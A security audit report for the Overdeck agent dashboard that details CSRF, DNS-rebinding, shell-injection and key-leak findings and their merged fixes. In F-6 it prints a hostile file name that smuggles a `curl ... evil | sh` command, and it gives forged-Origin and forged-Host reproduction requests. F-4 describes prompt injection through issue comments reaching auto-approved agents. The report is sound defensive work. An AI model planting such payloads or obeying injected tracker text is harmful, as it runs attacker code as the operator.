# Security audit, 2026-11-29 (PAN-5687)

This audit looks for every way someone without authorization can read Overdeck
data, send input to an agent, or run commands. The issue is
[PAN-5687](https://github.com/eltmon/overdeck/issues/5687).

**Outcome (2026-12-03):**
- Every critical, high and medium code finding is fixed and merged: F-1 to
  F-8, F-10 to F-13 and F-15 to F-22. F-14 is fixed except the rate-limit key,
  which stays on the secret hash by decision.
- F-1, F-2, F-3 and F-6 shipped to npm in `@overdeck/core` 0.92.1. Every
  other code fix in the table, F-16, F-4, F-7, F-8 and F-13 included, shipped
  in 0.93.0.
- The remote-service fixes (F-10, F-11, F-12, F-22 and the F-14 Worker
  fixes) are deployed on the account, connect and share Workers. The F-14
  webhook replay guard ([#5733](https://github.com/eltmon/overdeck/pull/5733),
  [#5734](https://github.com/eltmon/overdeck/pull/5734)) is dashboard code and
  shipped in 0.93.0.
- [#5707](https://github.com/eltmon/overdeck/pull/5707), merged, adds a
  permanent guard test over every dashboard route and raw Node listener.
- F-9 is a threat-model limitation, not a separate boundary. It is fixed by
  [#5754](https://github.com/eltmon/overdeck/issues/5754) for Claude Code
  agents (agent isolation), which also narrows F-4's auto-approval; residual
  risks R-1 to R-9 are listed in `configuration/agent-isolation.mdx`. The desktop follow-up
  [#5758](https://github.com/eltmon/overdeck/issues/5758) is fixed: the
  embedded server binds `127.0.0.1` unless `HOST` is set. The desktop follow-up
  [#5759](https://github.com/eltmon/overdeck/issues/5759) and the service
  follow-up [#5888](https://github.com/eltmon/overdeck/issues/5888) stay open.

## Severity scale

- **Critical:** someone without authorization can read Overdeck data, reach or
  drive an agent, or run commands.
- **High:** the same outcome needs one extra condition the attacker does not
  control, or the damage is limited to one area (for example a settings change
  that alters how work merges).
- **Medium:** information disclosure of low-value data, or a missing defense
  in depth behind a control that holds today.
- **Low:** hardening.

## How dashboard requests were authorized before this audit

The dashboard server binds `0.0.0.0:3011`. One global middleware, the remote
request gate (`src/dashboard/server/remote-request-gate.ts`), decides whether
a request to `/api/*` or `/events/*` may reach a route at all:

1. A Tailscale Funnel request reaches only `POST /hooks/*` and, when enabled,
   the public MCP surfaces.
2. A secure-channel request (Anywhere machine, phone or connector) is judged
   only by its channel-bound credential.
3. A request with a dashboard credential (internal token, root session cookie,
   device cookie, `odk_` bearer token) passes when its scopes satisfy
   `src/dashboard/server/route-scopes.ts`.
4. A request with **no credential** passes when it is a trusted local caller
   (`isTrustedLocalCaller` in `src/dashboard/server/routes/dashboard-auth.ts`):
   a loopback peer, or a host-local Docker-bridge peer.
5. Everything else gets 401.

Before F-1 and F-2 were fixed, the gate never read `Origin`, `Referer`,
`Sec-Fetch-Site` or `Host`. CSRF
protection is left to each route: a route is protected only if its handler
calls `rejectUnsafeDashboardMutationRequest` (credential, JSON content type,
trusted Origin, CSRF header) or `validateOrigin`. The operator's browser runs
on the same machine, so every request a web page makes to
`http://localhost:3011` arrives from a loopback peer and passes step 4.

WebSocket upgrades (`/ws/terminal`, `/ws/rpc`, `/ws/voice`, `/ws/autopreso`,
`/ws/linked/*`, `/ws/forward`, the knowledge viewer) all go through
`authorizeDashboardUpgrade` in `src/dashboard/server/ws-auth.ts`, which checks
Origin first and then requires a credential. Peer trust is not consulted
there, so the WebSocket surfaces do not share the problem below.

## Findings

Each finding says how it was confirmed. **Reproduced** means I ran it against
an isolated throwaway dashboard (its own `HOME` and `OVERDECK_HOME`, its own
tmux socket, no deacon, `127.0.0.1:3911`). **Read** means I traced the code
path end to end myself. **Reviewer** means a parallel read-only review traced
it. Every finding except the F-9 limitation was then fixed in its own pull
request (F-14's rate-limit key was kept by decision), and the table links each
fix.

| ID | Severity | Finding | Status |
| --- | --- | --- | --- |
| F-1 | critical | Any web page can call unguarded mutating routes (CSRF) | Fixed, [#5689](https://github.com/eltmon/overdeck/pull/5689) (merged) |
| F-2 | critical | DNS rebinding reads every GET route | Fixed, [#5691](https://github.com/eltmon/overdeck/pull/5691) (merged) |
| F-3 | high | Shell injection through `:issueId` in the Command Deck planning routes | Fixed, [#5694](https://github.com/eltmon/overdeck/pull/5694) (merged) |
| F-4 | high | Untrusted tracker text reaches agents that approve their own commands | Fixed, [#5806](https://github.com/eltmon/overdeck/pull/5806) (merged; released in 0.93.0): only owner, member and collaborator comments reach the prompt, and all tracker text is enveloped as untrusted. Auto-approval is narrowed by [#5754](https://github.com/eltmon/overdeck/issues/5754): an isolated Claude Code agent runs Bash only in the sandbox with no unsandboxed retry, and its deny rules hold even when the hook answers allow |
| F-5 | high | `GET /api/settings` returns API keys and tracker tokens unmasked | Fixed, [#5737](https://github.com/eltmon/overdeck/pull/5737) (merged), with `/api/settings/resolved`, Compare settings and provider-env conflicts; follow-ups [#5738](https://github.com/eltmon/overdeck/issues/5738), [#5739](https://github.com/eltmon/overdeck/issues/5739) |
| F-6 | high | Workspace file names reach a shell in the clean preview | Fixed, [#5703](https://github.com/eltmon/overdeck/pull/5703) (merged) |
| F-7 | medium | Any Docker container on the host is a trusted local caller | Fixed, [#5811](https://github.com/eltmon/overdeck/pull/5811) (merged; released in 0.93.0): only the managed Traefik container is trusted |
| F-8 | medium | The git and `gh` shims guard where an agent pushes from, not what it does | Fixed, [#5816](https://github.com/eltmon/overdeck/pull/5816) and [#5820](https://github.com/eltmon/overdeck/pull/5820) (merged; released in 0.93.0) |
| F-9 | limitation | Any agent can type into another agent's Herdr pane. Not a separate boundary: agents run as the operator's user and can act as the operator (see F-9 below) | Fixed by [#5754](https://github.com/eltmon/overdeck/issues/5754) for Claude Code agents: agent tokens for hooks and the CLI, a sandbox that hides the operator credential and the terminal sockets, and no local trust for isolated process trees. Other harnesses get the token change only; residual risks R-1 to R-9 in `configuration/agent-isolation.mdx` ([#5699](https://github.com/eltmon/overdeck/issues/5699) closed as tracked there) |
| F-10 | medium | Connect: any device on an account can take over another machine's directory entry | Fixed, [#5724](https://github.com/eltmon/overdeck/pull/5724) and [#5732](https://github.com/eltmon/overdeck/pull/5732) (merged); deployed 2026-12-01 (account, then connect Worker) |
| F-11 | medium | Account: device-flow consent phishing yields a device token | Fixed, [#5854](https://github.com/eltmon/overdeck/pull/5854) (merged; account Worker deployed 2026-12-02): the Authorize step shows where and when the sign-in was requested and what the token can do |
| F-12 | medium | Share and connect: TURN credentials can be minted without limit | Fixed, [#5731](https://github.com/eltmon/overdeck/pull/5731) (merged); deployed (connect Worker 2026-12-01, share Worker 2026-12-02) |
| F-13 | medium | Electron 40 in the desktop app has unpatched advisories | Fixed, [#5755](https://github.com/eltmon/overdeck/pull/5755) (Electron 43.8.13) and window hardening [#5757](https://github.com/eltmon/overdeck/pull/5757) (merged; released in 0.93.0). Follow-up [#5758](https://github.com/eltmon/overdeck/issues/5758) fixed: the embedded server binds `127.0.0.1` unless `HOST` is set. Follow-up [#5759](https://github.com/eltmon/overdeck/issues/5759) stays open |
| F-14 | low | Remote-service hardening: revoked sockets live on, inbox replay, smee URL in diagnostics, inbox secret in error logs, inbox rate-limit bypass | Revoked sockets: [#5727](https://github.com/eltmon/overdeck/pull/5727) (merged). Secret in logs, smee URL and wrong-secret cost: [#5726](https://github.com/eltmon/overdeck/pull/5726) and [#5731](https://github.com/eltmon/overdeck/pull/5731) (merged). Replay: [#5733](https://github.com/eltmon/overdeck/pull/5733) and [#5734](https://github.com/eltmon/overdeck/pull/5734) (merged). Rate-limit key: kept on the secret hash by decision, see below |
| F-15 | low | Smaller command-building and path issues (`JSON.stringify` as shell quoting, agent id path join) | Fixed, [#5740](https://github.com/eltmon/overdeck/pull/5740) and [#5744](https://github.com/eltmon/overdeck/pull/5744) (merged) |
| F-16 | high | The stub-UI scan runs branch file names through a shell when a review starts (found by the #5703 review) | Fixed, [#5708](https://github.com/eltmon/overdeck/pull/5708) (merged); [#5706](https://github.com/eltmon/overdeck/issues/5706), which tracked the remaining shell template strings, is closed |
| F-17 | high | The AI status review logs the provider API key to `dashboard.log` (`routes/command-deck.ts` near line 983, found by the #5694 review) | Fixed, [#5716](https://github.com/eltmon/overdeck/pull/5716) (merged); existing `dashboard.log` files may still hold the key, so rotation is the operator's call |
| F-18 | high | The dashboard supervisor (127.0.0.1:3012) accepted a cross-site `POST /restart-dashboard` and DNS-rebinding reads of `/status` (found by the #5707 review) | Fixed, [#5715](https://github.com/eltmon/overdeck/pull/5715) (merged) |
| F-19 | medium | `GET /api/command-deck/activity/:issueId` joins an unvalidated id into a read path (found by the #5694 review) | Fixed, [#5742](https://github.com/eltmon/overdeck/pull/5742) (merged) |
| F-20 | medium | Secrets can reach logs, process lists and launcher files: js-yaml error excerpts, tmux `env` command lines, `export` launcher lines (found by the #5716 review) | Fixed, [#5741](https://github.com/eltmon/overdeck/pull/5741) (merged) |
| F-21 | follow-up | Deep-wipe relies only on the gate; require the CSRF token on it and the other destructive routes (raised by the #5707 review) | Fixed, [#5748](https://github.com/eltmon/overdeck/pull/5748) (merged) |
| F-22 | medium | Account: an approved sign-in could replace an existing machine's device (found while fixing F-11) | Fixed, [#5858](https://github.com/eltmon/overdeck/pull/5858) (released in 0.93.0) and [#5859](https://github.com/eltmon/overdeck/pull/5859) (account Worker deployed 2026-12-03). Advisory [GHSA-jprc-cmj5-5rvr](https://github.com/eltmon/overdeck/security/advisories/GHSA-jprc-cmj5-5rvr) |

### F-1 (critical): any web page can call unguarded mutating routes

**Confirmed:** reproduced. **Fix:** [#5689](https://github.com/eltmon/overdeck/pull/5689).

The gate passes an uncredentialed loopback request (step 4 above). Of the 450
non-GET routes the scan below found, 144 have no guard call in their handler
and 87 more pass `request` to a delegate that may or may not check it. Many of
these routes read their body with a `readJsonBody` helper that ignores
`Content-Type`:

- `src/dashboard/server/routes/workspaces.ts:869`
- `src/dashboard/server/routes/issues.ts:190`
- `src/dashboard/server/routes/misc/shared.ts:130`
- `src/dashboard/server/routes/specialists/shared.ts:102`

A cross-site HTML form can therefore send `Content-Type: text/plain` with a
JSON body and no CORS preflight, and the route acts on it. Only POST (and GET)
is reachable this way; PUT, PATCH and DELETE need a preflight the server does
not grant.

Examples of routes that are reachable:

- `POST /api/issues/:id/deep-wipe` (`routes/issues.ts:513`): destroys the
  workspace, branches and tracker state.
- `POST /api/issues/:issueId/merge` (`routes/workspaces/merge-ops.ts:1205`).
- `POST /api/agents/:id/answer-question` (`routes/agents/permissions.ts:214`):
  answers an agent's question, that is, drives the agent.
- `POST /api/update/install` (`routes/misc/updates.ts:51`).
- `POST /api/shutdown` (`routes/shutdown.ts:104`).
- The PAN-5688 pair, `POST /api/projects/:projectKey/auto-merge-default` and
  `/swarm-policy`.

The 11 non-GET routes that call only `rejectUnauthorizedDashboardRequest` were
also exposed to a page on another `localhost` port. Such a page is same-site,
so the `SameSite=Strict` session cookie rides along.

**Reproduction:** a POST to `/api/project-mappings` with
`Origin: https://evil.example`, `Sec-Fetch-Site: cross-site` and a `text/plain`
JSON body returned 200 and changed stored state. A guarded route given the
same request returned 401.

**Shipped:** `@overdeck/core` 0.92.1.

**Fix:** rule 1b in the gate refuses, with 403 `cross-site`:

- a request whose `Origin` is present and not trusted;
- a request with no `Origin` but `Sec-Fetch-Site: cross-site` or `same-site`.

Exempt from the rule:

- requests carrying `Authorization: Bearer` or the internal-token header;
- secure-channel requests;
- the share-probe and GitHub webhook routes.

The gate does not require a JSON content type. Documented agent curls send
curl's default form encoding and no `Origin`, so such a rule would break them,
while browsers always send `Origin` on a cross-site POST.

**Callers proved on the throwaway stack with the fix built in:**

- the real `pan` binary;
- the exact hook curl shapes;
- the real MCP client with an `odk_` token;
- the UI in Chromium on `127.0.0.1` and `localhost` (57 API calls, none refused);
- `overdeck.localhost` with Traefik's forwarded headers;
- the desktop app's origin;
- the smee webhook relay.

### F-2 (critical): DNS rebinding reads every GET route

**Confirmed:** reproduced. **Fix:** [#5691](https://github.com/eltmon/overdeck/pull/5691), merged.

A page on an attacker's domain that re-resolves to `127.0.0.1` makes
same-origin requests to the dashboard. They arrive from a loopback peer with
`Host: <attacker domain>` and no credential, so the gate passed them, and the
browser let the page read the responses. Nothing checked `Host`. Because the
requests are same-origin, every unguarded mutation (any method) was reachable
too.

**Reproduction:** `GET /api/settings` with `Host: evil.example:3911` returned
200 and the full settings JSON. `GET /api/conversations` also returned 200.

**Fix:** uncredentialed local trust now requires `Host` to name this machine.
Allowed: no `Host`, an IP literal, `localhost` and `*.localhost`, the Docker
host names, `*.ts.net`, this machine's hostname, a trusted origin's host, or
`OVERDECK_ALLOWED_HOSTS`.

### F-3 (high): shell injection through `:issueId` in the Command Deck planning routes

**Confirmed:** read, plus the old shell form run against a crafted directory.
**Fix:** [#5694](https://github.com/eltmon/overdeck/pull/5694), merged.

`POST /api/command-deck/planning/:issueId/status-review`
(`src/dashboard/server/routes/command-deck.ts:796` before the fix) builds
`workspacePath` from the unvalidated URL segment. It then runs
`cd "${workspacePath}" && git …` through `execAsync` four times (lines
889-892); `$()` and backticks expand inside the double quotes.
`POST …/upload` (line 1052) creates the planning directory for any `:issueId`,
which satisfies `status-review`'s existence check. Neither route validated the
id.

Before F-1 and F-2 a web page could chain the two requests, which made this
critical. With those fixes in place it needs a local or credentialed caller,
so it is rated high. The fix validates the id with `parseIssueId` in every
planning route and reads git with argv only.

### F-4 (high): untrusted tracker text reaches agents that approve their own commands

**Confirmed:** reviewer, with file references.

- **Agents approve their own commands.** Work, planning, flywheel and
  conversation agents run with every tool call approved: the auto-approve
  hook (`sync-sources/hooks/auto-approve-hook:72-95`) returns `allow` for
  their id prefixes, and existing installs are pinned to `bypass`. The ACP
  harness also auto-allows (`src/lib/acp/host.ts:417`).
- **Untrusted text reaches their prompts unframed.** Issue comments from any
  author go into the work-agent prompt
  (`src/lib/cloister/work-agent-prompt.ts:273-305`), and backlog issue bodies
  go to the sequencer (`src/lib/backlog/backlog-input.ts:170-175`). Nothing
  marks this text as untrusted data, and no code checks the comment author's
  association.
- **The per-agent token is not a boundary.** An agent's MCP token excludes
  `admin`, but every agent runs as the operator's user and can read
  `~/.overdeck/internal-token`, which is `admin`.

So on a public repository, a stranger's comment can become commands run as
the operator, if the model follows it.

**Fix:** [#5806](https://github.com/eltmon/overdeck/pull/5806), merged and
released in 0.93.0. Only comments from owners, members and collaborators
reach the work-agent prompt, and all tracker text is enveloped as untrusted
data. Narrowing auto-approval for agents that read public input is part of the
agent-isolation design in [#5754](https://github.com/eltmon/overdeck/issues/5754).

### F-5 (high): `GET /api/settings` returns API keys and tracker tokens unmasked

**Confirmed:** read (`src/lib/settings-api.ts:707` returns `config.apiKeys`). Before F-2 this was readable by any web page through
DNS rebinding; now it needs a local or credentialed caller.

**Fix:** [#5737](https://github.com/eltmon/overdeck/pull/5737), merged. The
response masks stored API keys and tracker tokens, and so do
`/api/settings/resolved`, Compare settings and the provider-env conflicts.

### F-6 (high): workspace file names reach a shell in the clean preview

**Confirmed:** read. **Fix:** [#5703](https://github.com/eltmon/overdeck/pull/5703), merged. `GET /api/workspaces/:issueId/clean/preview` runs
`git show ${compareRef}:${relativePath}` through `execAsync` with each code
file name unquoted (`src/dashboard/server/routes/workspaces/stash-clean.ts:329`).
A file named `a;curl${IFS}evil|sh;b.ts` committed on a contributor's branch
runs as the dashboard process when the operator opens the preview.

### F-7 (medium): any Docker container on the host is a trusted local caller

**Confirmed:** read. `localPeerKind`
(`src/dashboard/server/routes/dashboard-auth.ts`) treats a peer on a host
Docker bridge with no `X-Forwarded-For` as local. So a workspace dev stack
running project code gets uncredentialed admin access to the dashboard API.
The code documented this as intentional, for the managed Traefik.

**Fix:** [#5811](https://github.com/eltmon/overdeck/pull/5811), merged and
released in 0.93.0. Only the managed Traefik container is trusted as a local
Docker peer.

### F-8 to F-15

These are summarized in the table, which links the fix for each. The evidence
below is the code as it was before the fix:

- **F-8:** the git guard (`src/lib/launcher-git-guard.ts:548-558`) refuses
  pushes only from the wrong branch. Force push, `HEAD:main`, branch delete
  and `--no-verify` pass. The `gh` shim guards only four labels.
- **F-9 (threat-model limitation, downgraded from medium):** Herdr's
  `pane.send_text` (`src/lib/terminal-backends/herdr-api.ts:76`) has no sender
  check, but the socket is not a separate boundary. Agents run as the
  operator's uid, and the Herdr socket sits at a well-known path
  (`src/lib/terminal-backends/select.ts:105`), so file permissions cannot
  separate them from the server. More importantly, an agent can already act
  as the operator: its own hooks read `~/.overdeck/internal-token`
  (`sync-sources/hooks/pan-hook-lib.sh:274-275`), a full operator credential
  on the dashboard. A command-text hook like `tmux-send-keys-guard` would be
  defeated by `eval` or a variable, so none is added (Flywheel decision,
  2026-11-30). The fix is agent isolation, designed in
  [#5754](https://github.com/eltmon/overdeck/issues/5754): per-agent tokens for
  hooks and the CLI, an operator credential that agent processes cannot read
  (a separate uid or the harness sandbox), and a non-Claude equivalent. It
  shares its root with F-4 ([#5696](https://github.com/eltmon/overdeck/issues/5696),
  closed by the #5806 fix), a prompt-injected, auto-approved agent holding the
  operator token. **Fixed by PAN-5754 for Claude Code agents:** isolated agents
  (every token role but `conversation` and `flywheel`) authenticate with their
  own agent token, run Bash in Claude Code's sandbox with the operator secret
  set and the Herdr/tmux socket directories masked, and are never trusted local
  callers. Residual risks: R-1 (the verification gate and deploy run workspace
  code unsandboxed), R-2 (harnesses without a sandbox keep file access), R-3
  (`allow_docker`), R-4 (Overdeck state writes), R-5 (MCP servers outside the
  sandbox), R-6 (no peer rule on macOS), R-7 (harness logins), R-8
  (`config.yaml`), R-9 (other agents' per-agent files).
- **F-10:**
  `services/connect/src/directory-state.ts:326-352` never compares the row's
  `deviceId` with the caller.
- **F-11:** `services/account/src/device-flow.ts:97`, `:165-171`.
- **F-12:** `services/share/src/room-state.ts:271`,
  `services/connect/src/ice-relay.ts:22-47`.
- **F-13:** Electron 40.10.6 in `apps/desktop`; the fixes need 41.10.6 or later.
- **F-14:** remote-service hardening items.
  - **Replay:** the fix keys on the signed body, not on `X-GitHub-Delivery`, because that header
    (and `X-GitHub-Event`) is unsigned. A replayed POST to an inbox URL also gets a fresh
    directory event id and receive time, so the guard sits in the trigger core and the GitHub
    webhook route on the machine. GitHub signatures carry no timestamp, so it is a 7-day window.
  - **Rate-limit key:** `INBOX_LIMIT` stays keyed on the secret hash (Flywheel decision,
    2026-11-30). Keying it on the Durable Object id would let anyone who knows the id throttle
    a live inbox, and a wrong secret is now cheap: an index probe, with no body read.
- **F-15:** smaller command-building and path issues.

## Permanent guard

[#5707](https://github.com/eltmon/overdeck/pull/5707) adds
`src/dashboard/server/__tests__/route-auth-policy.test.ts` and the declaration
module `src/dashboard/server/route-auth-policy.ts`. The test:

- **Enumerates every route** by building `makeRoutesLayer` against a recording
  router. This also sees routes registered while a layer is built, such as
  `GET /ws/rpc`. It reads no source text.
- **Checks every `/api` and `/events` route against the gate.** Each one must
  get the exact refusal: 403 `cross-site` for a cross-site page, 403
  `host-not-allowed` for a DNS-rebinding page, and 401 for a LAN peer with no
  credential. Only the gate's declared allowlists are exempt.
- **Serves `makeRoutesLayer` itself.** It covers both cross-site branches, the
  rebinding Host, a LAN peer, and a trusted-local positive control, so removing
  the gate from the layer fails the test.
- **Requires every other route to be declared** in `UNGATED_ROUTE_POLICIES`
  with its guard and a reason, with no stale entries. Its first run found
  `GET /oauth/account/callback`, which the static scan below had missed.
- **Accounts for every raw Node listener.** It checks the listeners and
  `server.on` wrappers that `installRawNodeHandlers` (`server.ts`) adds against
  `RAW_NODE_HANDLERS`, so a new `server.on('upgrade')` fails the test.

The supervisor has its own route table (`src/supervisor/request-gate.ts`, from
F-18). Every route there carries an auth policy, and the server dispatches
only through that table.

## Release notes

`@overdeck/core` 0.92.1 shipped F-1, F-2, F-3 and F-6. Before releasing:

- **CI:** `main` CI was green on the release commit.
- **Clean install:** `npx @overdeck/core@0.92.1 --version` from an empty
  cache and an empty global prefix printed `0.92.1`.
- **Local preflight:** the release preflight's local test suite was skipped
  on this evidence. Its 18 red files re-ran to 4, and those 4 fail
  identically on the pre-fix base (a missing `tsx` file in the clone's
  `node_modules`, and agent-environment detection).

The release workflow's npm job then failed: the 469 MB desktop package took
longer than its 20-minute visibility wait. The version was not staged, and npm
showed `@overdeck/desktop@0.92.1` with CI's integrity hash, so the failed job
was re-run. Its script skips versions that are already published.

`@overdeck/core` 0.93.0 shipped the rest of the code fixes, F-4, F-7, F-8
and F-13 among them. A clean install (`npx @overdeck/core@0.93.0 --version`
from an empty cache and global prefix) printed `0.93.0`. The account Worker
was deployed from `main` after that release, with D1 migrations 0006 to 0008
applied first.

## What was checked and found sound

- **WebSocket upgrades:** every `/ws/*` surface checks Origin and then
  requires a credential; peer trust is never consulted.
- **Session mint:** checks Origin, so a rebinding page cannot mint a cookie.
- **File serving:** the static SPA, explorer, attachments, artifacts and the
  knowledge viewer confine paths to their roots (reviewer).
- **Remote services:** D1 queries are parameterized, tokens and codes are
  stored hashed, admin needs the owner id plus CSRF plus Origin, every `/v1`
  handler is scoped to the caller's user, and the Creem webhook HMAC is
  compared in constant time (reviewer).
- **Dependencies:** `bun audit` finds no critical advisories. The high
  advisories other than Electron are in dev-only packages or on code paths
  Overdeck does not use.

## Route and surface inventory

### Remote and WebSocket surfaces

| Surface | Code | Guard |
| --- | --- | --- |
| `/ws/terminal` | `src/dashboard/server/ws-terminal.ts` | `authorizeDashboardUpgrade`, scope `operate` |
| `/ws/rpc` | `src/dashboard/server/ws-rpc.ts`, `ws-rpc-auth.ts` | `authorizeRpcUpgrade`, per-scope method group |
| `/ws/voice` | `src/dashboard/server/ws-voice.ts` | `authorizeDashboardUpgrade`, `admin` |
| `/ws/autopreso` | `src/dashboard/server/ws-autopreso.ts` | `authorizeDashboardUpgrade`, `admin` |
| `/ws/linked/<env>/terminal` | `src/dashboard/server/ws-linked.ts` | `authorizeDashboardUpgrade`, `admin` |
| `/ws/forward` | `src/dashboard/server/ws-forward.ts` | `authorizeDashboardUpgrade`, `forward`, channel only |
| Knowledge viewer proxy | `src/dashboard/server/routes/knowledge-viewer.ts` | `authorizeViewerRequest` |
| Workspace wake hosts | `src/dashboard/server/routes/workspace-wake.ts` | `isTrustedLocalNodeRequest` |
| Secure channels (Noise) | `src/dashboard/server/channel-listener.ts` | pinned key or live pairing credential |
| Shared Sessions Worker | `services/share/` | host token, lobby admit, invited accounts (see F-12, F-14) |
| Account service Worker | `services/account/` | session + CSRF + Origin, owner-only admin (see F-11) |
| Connect service Worker | `services/connect/` | device token per account (see F-10, F-14) |

### HTTP routes

The table lists every `HttpRouter.add` registration a static scan found under
`src/dashboard/server/` (778 registrations). The runtime enumeration in the
permanent guard is authoritative; it also found `GET /oauth/account/callback`. The last column is the guard call a
static scan found in the handler body. `delegate(request)` means the handler
passes the request to another function, which may check it. `none` means the
handler contains no guard call; for a non-GET route that means only the
global gate stands in front of it.

| Method | Path | Registered at | Guard found in the handler |
| --- | --- | --- | --- |
| GET | `/api/access-tokens` | `src/dashboard/server/routes/access-tokens.ts:50` | rejectUnauthorizedDashboardRequest |
| POST | `/api/access-tokens` | `src/dashboard/server/routes/access-tokens.ts:62` | rejectUnsafeDashboardMutationRequest |
| DELETE | `/api/access-tokens/:id` | `src/dashboard/server/routes/access-tokens.ts:100` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/account` | `src/dashboard/server/routes/account.ts:44` | rejectUnauthorizedDashboardRequest |
| POST | `/api/account/sign-in` | `src/dashboard/server/routes/account.ts:61` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/admin/conversations/backfill-titles` | `src/dashboard/server/routes/admin.ts:102` | hasDashboardInternalToken |
| GET | `/api/agent-directory` | `src/dashboard/server/routes/agent-directory.ts:43` | validateOrigin |
| GET | `/api/agent-requests` | `src/dashboard/server/routes/agent-requests.ts:238` | none |
| POST | `/api/agent-requests/:id/secret` | `src/dashboard/server/routes/agent-requests.ts:247` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/agent-requests/:id/linked` | `src/dashboard/server/routes/agent-requests.ts:262` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/agent-requests/:id/decline` | `src/dashboard/server/routes/agent-requests.ts:277` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/agents/:id/cloister-health` | `src/dashboard/server/routes/agents/control.ts:30` | none |
| GET | `/api/agents/:id/handoff/suggestion` | `src/dashboard/server/routes/agents/control.ts:48` | none |
| POST | `/api/agents/:id/handoff` | `src/dashboard/server/routes/agents/control.ts:98` | none |
| GET | `/api/agents/:id/cost` | `src/dashboard/server/routes/agents/control.ts:143` | validateOrigin |
| POST | `/api/agents/:id/delivery-method` | `src/dashboard/server/routes/agents/control.ts:258` | delegate(request) |
| POST | `/api/agents/:id/switch-model` | `src/dashboard/server/routes/agents/control.ts:292` | none |
| GET | `/api/agents/:id/output` | `src/dashboard/server/routes/agents/conversation.ts:117` | delegate(request) |
| GET | `/api/agents/:id/conversation` | `src/dashboard/server/routes/agents/conversation.ts:322` | delegate(request) |
| GET | `/api/agents/:id/conversation/tool-body/:toolUseId` | `src/dashboard/server/routes/agents/conversation.ts:338` | delegate(request) |
| GET | `/api/agents/:id/subagents` | `src/dashboard/server/routes/agents/conversation.ts:367` | none |
| GET | `/api/agents/:id/activity` | `src/dashboard/server/routes/agents/conversation.ts:386` | delegate(request) |
| GET | `/api/agents/:id/files` | `src/dashboard/server/routes/agents/conversation.ts:404` | none |
| GET | `/api/agents/:id/timeline` | `src/dashboard/server/routes/agents/conversation.ts:440` | delegate(request) |
| POST | `/api/agents/:id/effort` | `src/dashboard/server/routes/agents/effort.ts:15` | delegate(request) |
| POST | `/api/agents/:id/resume` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:61` | none |
| POST | `/api/agents/:id/recover` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:175` | none |
| POST | `/api/agents/:id/restart` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:256` | none |
| POST | `/api/agents/:id/restart-fresh` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:435` | none |
| POST | `/api/agents/restart-all` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:641` | none |
| POST | `/api/agents/:id/reset-session` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:715` | none |
| GET | `/api/agents/restart-with-current-config` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:836` | none |
| POST | `/api/agents/restart-with-current-config` | `src/dashboard/server/routes/agents/lifecycle-restart.ts:919` | none |
| POST | `/api/agents/:id/suspend` | `src/dashboard/server/routes/agents/lifecycle-stop.ts:156` | none |
| POST | `/api/agents/:id/pause` | `src/dashboard/server/routes/agents/lifecycle-stop.ts:204` | validateOrigin |
| POST | `/api/agents/:id/unpause` | `src/dashboard/server/routes/agents/lifecycle-stop.ts:342` | validateOrigin |
| POST | `/api/agents/:id/lifecycle` | `src/dashboard/server/routes/agents/lifecycle.ts:58` | delegate(request) |
| GET | `/api/agents` | `src/dashboard/server/routes/agents/listing.ts:64` | none |
| GET | `/api/agents/:id/git-info` | `src/dashboard/server/routes/agents/listing.ts:287` | none |
| GET | `/api/agents/:id/tmux-alive` | `src/dashboard/server/routes/agents/listing.ts:323` | none |
| GET | `/api/agents/:id/has-session` | `src/dashboard/server/routes/agents/listing.ts:338` | none |
| POST | `/api/agents/:id/poke` | `src/dashboard/server/routes/agents/messaging.ts:196` | none |
| GET | `/api/agents/:id/pane-choice` | `src/dashboard/server/routes/agents/permissions.ts:94` | none |
| POST | `/api/agents/:id/pane-choice` | `src/dashboard/server/routes/agents/permissions.ts:104` | validateOrigin |
| GET | `/api/agents/:id/pending-questions` | `src/dashboard/server/routes/agents/permissions.ts:122` | none |
| POST | `/api/agents/:id/answer-question` | `src/dashboard/server/routes/agents/permissions.ts:214` | none |
| POST | `/api/agents/:id/plan-action` | `src/dashboard/server/routes/agents/permissions.ts:236` | none |
| POST | `/api/internal/agents/:id/permissions/request` | `src/dashboard/server/routes/agents/permissions.ts:281` | delegate(request) |
| POST | `/api/agents/:id/permissions/:requestId/respond` | `src/dashboard/server/routes/agents/permissions.ts:366` | validateOrigin |
| GET | `/api/agents/:id/health-history` | `src/dashboard/server/routes/agents/runtime-events.ts:14` | delegate(request) |
| POST | `/api/agents/:id/heartbeat` | `src/dashboard/server/routes/agents/runtime-events.ts:112` | delegate(request) |
| POST | `/api/agents/:id/work-complete` | `src/dashboard/server/routes/agents/runtime-events.ts:133` | delegate(request) |
| POST | `/api/agents/:id/stuck` | `src/dashboard/server/routes/agents/runtime-events.ts:150` | delegate(request) |
| POST | `/api/agents/:id/classify-completion` | `src/dashboard/server/routes/agents/runtime-events.ts:171` | none |
| POST | `/api/agents/:id/plan-checklist` | `src/dashboard/server/routes/agents/runtime-events.ts:186` | delegate(request) |
| GET | `/api/agents/:id/runtime` | `src/dashboard/server/routes/agents/runtime-events.ts:215` | none |
| POST | `/api/agents` | `src/dashboard/server/routes/agents/spawn.ts:98` | rejectUnsafeDashboardMutationRequest |
| POST | `/api/anywhere/trusted-origins` | `src/dashboard/server/routes/anywhere.ts:69` | rejectUnsafeDashboardMutationRequest |
| GET | `/api/anywhere/status` | `src/dashboard/server/routes/anywhere.ts:153` | rejectUnauthorizedDashboardRequest |
| POST | `/api/anywhere/relay-check` | `src/dashboard/server/routes/anywhere.ts:183` | rejectUnauthorizedDashboardRequest |
| GET | `/a/:slug` | `src/dashboard/server/routes/artifacts.ts:229` | delegate(request) |
| GET | `/api/artifacts/:slug` | `src/dashboard/server/routes/artifacts.ts:245` | rejectUnauthorizedDashboardRequest |
| GET | `/api/workspaces/:issueId/artifacts` | `src/dashboard/server/routes/artifacts.ts:259` | rejectUnauthorizedDashboardRequest |
| GET | `/api/artifacts/:slug/thumbnail` | `src/dashboard/server/routes/artifacts.ts:273` | rejectUnauthorizedDashboardRequest |
